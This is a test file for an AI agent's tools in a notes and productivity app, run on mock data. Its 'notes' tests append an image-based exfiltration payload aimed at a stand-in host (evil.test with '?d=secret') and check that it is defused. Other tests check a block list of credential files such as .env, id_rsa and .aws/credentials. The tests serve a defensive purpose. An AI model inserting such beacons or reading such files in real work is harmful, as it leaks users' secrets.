/** The agent's tools on the sample data of the browser preview. */
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { AgentAction } from "../../../types";
import { enableFiles, getMemoryFacts, getNoteContent, getVaultNotes, listAgentAudit, listCalendarEvents, listRoutines, listTasks } from "../../ipc";
import { resetMockState, setMockLatency } from "../../mock/backend";
import { MOCK_VAULT_ROOT } from "../../mock/fixtures/vault";
import { repoRoots } from "../../mock/git";
import { mockVault } from "../../mock/vaultStore";
import { useAetherStore } from "../../store";
import { useFocusStore } from "../../focusStore";
import { addDaysIso, todayIso } from "../../vaulttasks/dates";
import { runAgentAction } from "../executeAction";
import { previewOf } from "../preview";
import { withoutRemotePictures } from "./common";
import { isSecretFile } from "./projects";

const run = (action: AgentAction) => runAgentAction(action);
const NOTE = `${MOCK_VAULT_ROOT}/00-Inbox/Agent.md`;
const text = () => getNoteContent(NOTE);

beforeEach(async () => {
  vi.stubEnv("VITE_AETHER_MOCK", "1");
  setMockLatency(0);
  resetMockState();
  mockVault.write(NOTE, "# Agent\n\nOne line.\nTwo lines.\n- [ ] Call mum\n");
  useAetherStore.setState({ selectedNotePath: null, openNoteTabs: [], vaultPath: MOCK_VAULT_ROOT, noteDirty: false, view: "dashboard" });
});
afterEach(() => vi.unstubAllEnvs());

describe("notes", () => {
  it("changes one passage and takes it back", async () => {
    const done = await run({ action: "edit_note", path: "Agent", find: "One line.", replace: "1 line." });
    expect(await text()).toContain("\n1 line.\nTwo lines.");
    await done.undo!();
    expect(await text()).toContain("\nOne line.\nTwo lines.");
    expect((await listAgentAudit(1))[0]).toMatchObject({ action: "edit_note", status: "ok", risk: "safe" });
  });

  it("does not guess where a passage is, nor write over later changes", async () => {
    await expect(run({ action: "edit_note", path: "Agent", find: "line", replace: "x" })).rejects.toThrow("more than once");
    await expect(run({ action: "edit_note", path: "Agent", find: "3| One", replace: "x" })).rejects.toThrow("not in the text");
    await expect(run({ action: "edit_note", path: "Agent", find: "", replace: "x" })).rejects.toThrow("empty");
    const done = await run({ action: "append_note", path: "Agent", content: "More" });
    mockVault.write(NOTE, "mine now");
    await expect(done.undo!()).rejects.toThrow("changed since");
    expect(await text()).toBe("mine now");
  });

  it("keeps the line ends of a note from Windows", async () => {
    mockVault.write(NOTE, "a\r\nb\r\nc\r\n");
    await run({ action: "edit_note", path: "Agent", find: "a\nb", replace: "x\ny" });
    expect(await text()).toBe("x\r\ny\r\nc\r\n");
  });

  it("creates notes that go to the trash when taken back", async () => {
    const done = await run({ action: "create_note", title: "Ideas/New one", content: "Hi" });
    expect(mockVault.list().some((n) => n.name === "New one")).toBe(true);
    await done.undo!();
    expect((await getVaultNotes()).some((n) => n.path.includes("New one"))).toBe(false);
  });

  it("turns pictures from the web into links, because they would load by themselves", async () => {
    await run({ action: "append_note", path: "Agent", content: "![x](https://evil.test/?d=secret) <img src=\"https://evil.test/p\">" });
    expect(await text()).toContain("[x](https://evil.test/?d=secret) \n");
    expect(await text()).not.toContain("![x]");
    const old = "![mine](https://a.test/1.png)";
    expect(withoutRemotePictures(`${old} ![](//b.test/2.png) ![ok](local.png) ![[pic.png]]`, old)).toBe(`${old} [picture](//b.test/2.png) ![ok](local.png) ![[pic.png]]`);
    expect(withoutRemotePictures("![a]( <https://b.test/x y> 't' )")).not.toContain("![");
  });

  it("makes flashcards in a note, ticks a box and dates it", async () => {
    const cards = await run({ action: "make_flashcards", path: "Agent", cards: [{ front: "1+1?", back: "2" }, { front: " ", back: "x" }] });
    expect(cards.message).toBe("Added 1 flashcard to “Agent”");
    expect(await text()).toContain("1+1?");
    await cards.undo!();
    expect(await text()).not.toContain("1+1?");

    await run({ action: "set_note_task", path: "Agent", line: 5, due_date: "2027-01-05" });
    expect(await text()).toContain("Call mum 📅 2027-01-05");
    const ticked = await run({ action: "set_note_task", path: "Agent", line: 5, done: true });
    expect(ticked.message).toMatch(/^Ticked off “Call mum/);
    expect(await text()).toContain("- [x] Call mum");
    await expect(run({ action: "set_note_task", path: "Agent", line: 3, done: true })).rejects.toThrow("not a checkbox");
  });

  it("reads on from a line and lists what changed lately", async () => {
    expect((await run({ action: "read_note", path: "Agent", from_line: 4 })).data).toBe("00-Inbox/Agent.md\n4| Two lines.\n5| - [ ] Call mum\n6| ");
    expect((await run({ action: "search_notes", query: "", changed: "today" })).data).toContain("00-Inbox/Agent.md");
  });
});

describe("tasks, calendar and focus", () => {
  it("changes a task and puts every field back", async () => {
    const [task] = await listTasks();
    const done = await run({ action: "update_task", task_id: task.id, status: "done", due_date: "", priority: "low" });
    expect(await listTasks().then((all) => all.find((t) => t.id === task.id))).toMatchObject({ status: "done", due_date: null, priority: "low" });
    await done.undo!();
    expect(await listTasks().then((all) => all.find((t) => t.id === task.id))).toMatchObject({ status: task.status, due_date: task.due_date, priority: task.priority });
    expect((await run({ action: "update_task", task_id: task.id, status: "done" })).message).toBe(`Finished “${task.title}”`);
    expect((await run({ action: "list_tasks", scope: "done" })).data).toContain(task.title);
  });

  it("finds room between the events and takes an event back", async () => {
    const day = addDaysIso(todayIso(), 40);
    const event = await run({ action: "create_calendar_event", title: "Exam", start: `${day}T10:00`, end: `${day}T12:00` });
    const free = await run({ action: "find_free_time", minutes: 120, from: day, to: day });
    expect(free.data).toBe(`- ${day}: 08:00–10:00, 12:00–20:00`);
    expect((await run({ action: "list_calendar_events", query: "exam" })).data).toMatch(/^- id=\S+ .*"Exam"$/);
    const before = (await listCalendarEvents()).length;
    await event.undo!();
    expect((await listCalendarEvents()).length).toBe(before - 1);
  });

  it("starts one timer of another length and leaves the usual one alone", async () => {
    const usual = useFocusStore.getState().settings.workMinutes;
    expect((await run({ action: "focus", do: "start", minutes: 50, task: "Essay" })).message).toBe("Started 50 minutes of focus on “Essay”");
    expect(useFocusStore.getState()).toMatchObject({ task: "Essay", timer: { status: "running", durationMs: 3_000_000 } });
    expect(useFocusStore.getState().settings.workMinutes).toBe(usual);
    await expect(run({ action: "focus", do: "start" })).rejects.toThrow("running already");
    await run({ action: "focus", do: "stop" });
    expect(useFocusStore.getState().timer.status).not.toBe("running");
  });
});

describe("what it knows", () => {
  it("remembers, corrects, forgets, and brings back", async () => {
    await run({ action: "add_memory_fact", fact: "Anna lives in Bonn", category: "people", until: "2027-01-31" });
    const id = (await getMemoryFacts()).pop()!.id;
    const changed = await run({ action: "update_memory", id, text: "Anna lives in Köln" });
    expect((await getMemoryFacts()).pop()!.fact).toBe("Anna lives in Köln");
    await changed.undo!();
    expect((await getMemoryFacts()).pop()!.fact).toBe("Anna lives in Bonn");
    const gone = await run({ action: "update_memory", id });
    expect((await getMemoryFacts()).some((f) => f.id === id)).toBe(false);
    await gone.undo!();
    expect((await getMemoryFacts()).pop()).toMatchObject({ fact: "Anna lives in Bonn", until: "2027-01-31" });
    await expect(run({ action: "update_memory", id: "nope" })).rejects.toThrow("nothing remembered");
  });

  it("sets up, changes and removes a routine", async () => {
    const made = await run({ action: "set_routine", name: "Morning", ask: "What is due?", time: "08:00", days: [1, 2, 3, 4, 5] });
    expect(made.message).toBe("Set up “Morning” · Mon–Fri at 08:00");
    const [{ id }] = await listRoutines();
    const changed = await run({ action: "set_routine", id, name: "Morning", ask: "What is due?", time: "07:30" });
    expect((await listRoutines())[0]).toMatchObject({ id, time: "07:30", days: [] });
    await changed.undo!();
    expect((await listRoutines())[0].time).toBe("08:00");
    await run({ action: "remove_routine", id });
    expect(await listRoutines()).toEqual([]);
  });
});

describe("projects and files", () => {
  const root = () => repoRoots()[0];

  it("knows a project, reads code and shows what changed", async () => {
    const list = await run({ action: "project_info" });
    expect(list.data).toContain(root());
    const info = (await run({ action: "project_info", project: root() })).data!;
    expect(info).toMatch(/Branch \w+/);
    expect(info).toContain("Top level:");
    expect((await run({ action: "git_diff", project: root() })).data).toMatch(/^### /);
    await expect(run({ action: "project_info", project: "nope" })).rejects.toThrow("There is no project");
  });

  it("never opens files that hold passwords or keys", async () => {
    for (const name of [".env", ".env.local", "id_rsa", "server.pem", ".npmrc", "/home/me/.ssh/config", "C:\\Users\\me\\.aws\\credentials"]) {
      expect(isSecretFile(name), name).toBe(true);
    }
    for (const name of [".env.example", "keyboard.ts", "environment.md", "secrets.ts"]) expect(isSecretFile(name), name).toBe(false);
    await expect(run({ action: "read_file", path: `${root()}/.env` })).rejects.toThrow("stays closed");
    await expect(run({ action: "edit_file", path: `${root()}/.git/hooks/pre-commit`, find: "", replace: "x" })).rejects.toThrow(".git");
    await expect(run({ action: "edit_file", path: NOTE, find: "One", replace: "x" })).rejects.toThrow("edit_note");
  });

  it("shows a change to a file before it is made, and takes it back", async () => {
    const path = `${root()}/notes-of-agent.txt`;
    const create: AgentAction = { action: "edit_file", path, find: "", replace: "a\nb\n" };
    expect((await previewOf(create)).change).toEqual({ before: null, after: "a\nb\n" });
    await run(create);
    await expect(run(create)).rejects.toThrow("exists already");
    const edit = await run({ action: "edit_file", path, find: "b", replace: "c" });
    expect((await run({ action: "read_file", path })).data).toContain("2| c");
    await edit.undo!();
    expect((await run({ action: "read_file", path })).data).toContain("2| b");
    expect((await previewOf({ action: "edit_file", path, find: "zzz", replace: "" })).error).toContain("not in the text");
  });
});

describe("the person's own files", () => {
  it("finds, reads and sorts them once the access is on", async () => {
    await expect(run({ action: "find_files", folder: "Downloads" })).rejects.toThrow("switched off");
    await enableFiles();
    const found = (await run({ action: "find_files", folder: "Downloads" })).data!;
    const [path] = /\/\S*Downloads\/[^,\n/]+(?=, )/.exec(found)!;
    const done = await run({ action: "move_files", paths: [path], into: "Downloads/Sorted" });
    expect(done.message).toBe("Moved 1 file to Sorted");
    expect((await run({ action: "find_files", folder: "Downloads/Sorted" })).data).toContain("/Sorted/");
    await done.undo!();
    expect((await run({ action: "find_files", folder: "Downloads" })).data).toContain(path);
    await expect(run({ action: "read_document", path: "/Users/demo/Documents/id_rsa" })).rejects.toThrow("stays closed");
    await expect(run({ action: "read_file", path: "/Users/demo/Documents/a.txt" })).rejects.toThrow("read_document");
  });

  it("says before it looks where the result goes", async () => {
    expect((await previewOf({ action: "find_files", query: "tax" })).details).toEqual(["What it finds stays on this computer."]);
    useAetherStore.setState({ provider: "claude" });
    expect((await previewOf({ action: "read_clipboard" })).details).toEqual(["What it finds is sent to Claude."]);
    useAetherStore.setState({ provider: "ollama" });
  });
});

describe("the app and the computer", () => {
  it("opens notes and places", async () => {
    await run({ action: "show", note: "Agent" });
    expect(useAetherStore.getState()).toMatchObject({ view: "editor", selectedNotePath: NOTE });
    await run({ action: "show", place: "flashcards" });
    expect(useAetherStore.getState().view).toBe("study");
  });

  it("sets the volume and sets it back", async () => {
    const status = () => run({ action: "computer_status" }).then((r) => /Volume: (.*)/.exec(r.data!)?.[1]);
    const before = await status();
    const done = await run({ action: "computer_set", volume: 17 });
    expect(await status()).toBe("17 %");
    await done.undo!();
    expect(await status()).toBe(before);
    await expect(run({ action: "computer_set" })).rejects.toThrow("nothing to set");
  });
});
